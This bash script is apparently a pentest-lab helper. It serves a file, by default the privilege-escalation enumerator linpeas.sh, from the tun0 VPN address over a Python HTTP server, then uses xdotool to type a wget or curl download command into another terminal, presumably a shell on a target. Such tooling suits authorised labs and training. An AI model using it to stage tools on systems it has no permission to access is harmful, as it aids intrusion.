#!/bin/bash
clear
echo ""
echo ""
echo -e "\033[1;32m-------- created by Nketiah - Godfred ----------- \033[0m"
sleep 0.2

echo -e "\e[1;32m       =========================\e[0m"
echo -e "\e[1;32m               FILE UPLOAD       \e[0m"
echo -e "\e[1;32m       =========================\e[0m"
echo ""
echo ""
echo -e "\033[1;32m#created by Nketiah - Godfred\033[0m"
sleep 0.4

working_directory="$(cd "$(dirname "$0")/.." && pwd)"

get_local_ip() {
    if ip addr show tun0 &>/dev/null; then
        ip addr show tun0 | grep 'inet ' | awk '{print $2}' | cut -d'/' -f1
    else
        echo "Error: tun0 not found."
        exit 1
    fi
}

generate_random_port() {
    echo $((RANDOM % 1000 + 8000))
}

check_file_exists() {
    local FILENAME=$1
    if [ ! -f "$FILENAME" ]; then
        echo -e "\033[1;31mFile '$FILENAME' does not exist. Please check the filename and try again.\033[0m"
        exit 1
    fi
}

start_http_server() {
    local IP=$(get_local_ip)
    local PORT=$(generate_random_port)

    read -p "Enter the filename to upload (press Enter for default = linpeas.sh): " INPUT_FILE
    INPUT_FILE=${INPUT_FILE:-"$working_directory/miscs/linpeas.sh"}
    check_file_exists "$INPUT_FILE"

    SERVE_DIR="$working_directory/miscs"
    echo "Serving files from: $SERVE_DIR"

    BASENAME=$(basename "$INPUT_FILE")
    TEMP_FILE_PATH="$SERVE_DIR/$BASENAME"

    # Copy if outside
    if [[ "$INPUT_FILE" != "$SERVE_DIR/"* ]]; then
        cp "$INPUT_FILE" "$TEMP_FILE_PATH"
        TEMP_FILE_COPIED=1
    else
        TEMP_FILE_COPIED=0
    fi

    echo "Choose the file transfer method:"
    echo "1) wget"
    echo "2) curl"
    read -p "Enter your choice (1 or 2): " CHOICE

    case $CHOICE in
        1) METHOD="wget";;
        2) METHOD="curl";;
        *) echo "Invalid choice. Defaulting to wget."; METHOD="wget";;
    esac

    guake --hide
    terminator -e "cd $SERVE_DIR && python3 -m http.server $PORT --bind $IP" &
    SERVER_PID=$!
    sleep 3

    if [ "$METHOD" == "wget" ]; then
        CMD="wget http://$IP:$PORT/$BASENAME"
    else
        CMD="curl -O http://$IP:$PORT/$BASENAME"
    fi

    TERMINATOR_WINDOWS=($(xdotool search --class "terminator"))
    FIRST_WINDOW=${TERMINATOR_WINDOWS[0]}
    SECOND_WINDOW=${TERMINATOR_WINDOWS[-1]}

    if [ -n "$SECOND_WINDOW" ]; then
        xdotool windowminimize "$SECOND_WINDOW"
    fi

    if [ -n "$FIRST_WINDOW" ]; then
        xdotool windowactivate "$FIRST_WINDOW"
        sleep 1
        xdotool type "$CMD"
        xdotool key Return
    fi

    echo "Press Ctrl+C to stop the server when done."
    trap 'cleanup' SIGINT

    cleanup() {
        echo ""
        echo "Stopping server..."
        kill $SERVER_PID 2>/dev/null
        if [ "$TEMP_FILE_COPIED" -eq 1 ] && [ -f "$TEMP_FILE_PATH" ]; then
            rm -f "$TEMP_FILE_PATH"
            echo "Temporary file '$BASENAME' deleted after upload."  
        fi
        exit 0
    }

    wait $SERVER_PID
}

start_http_server
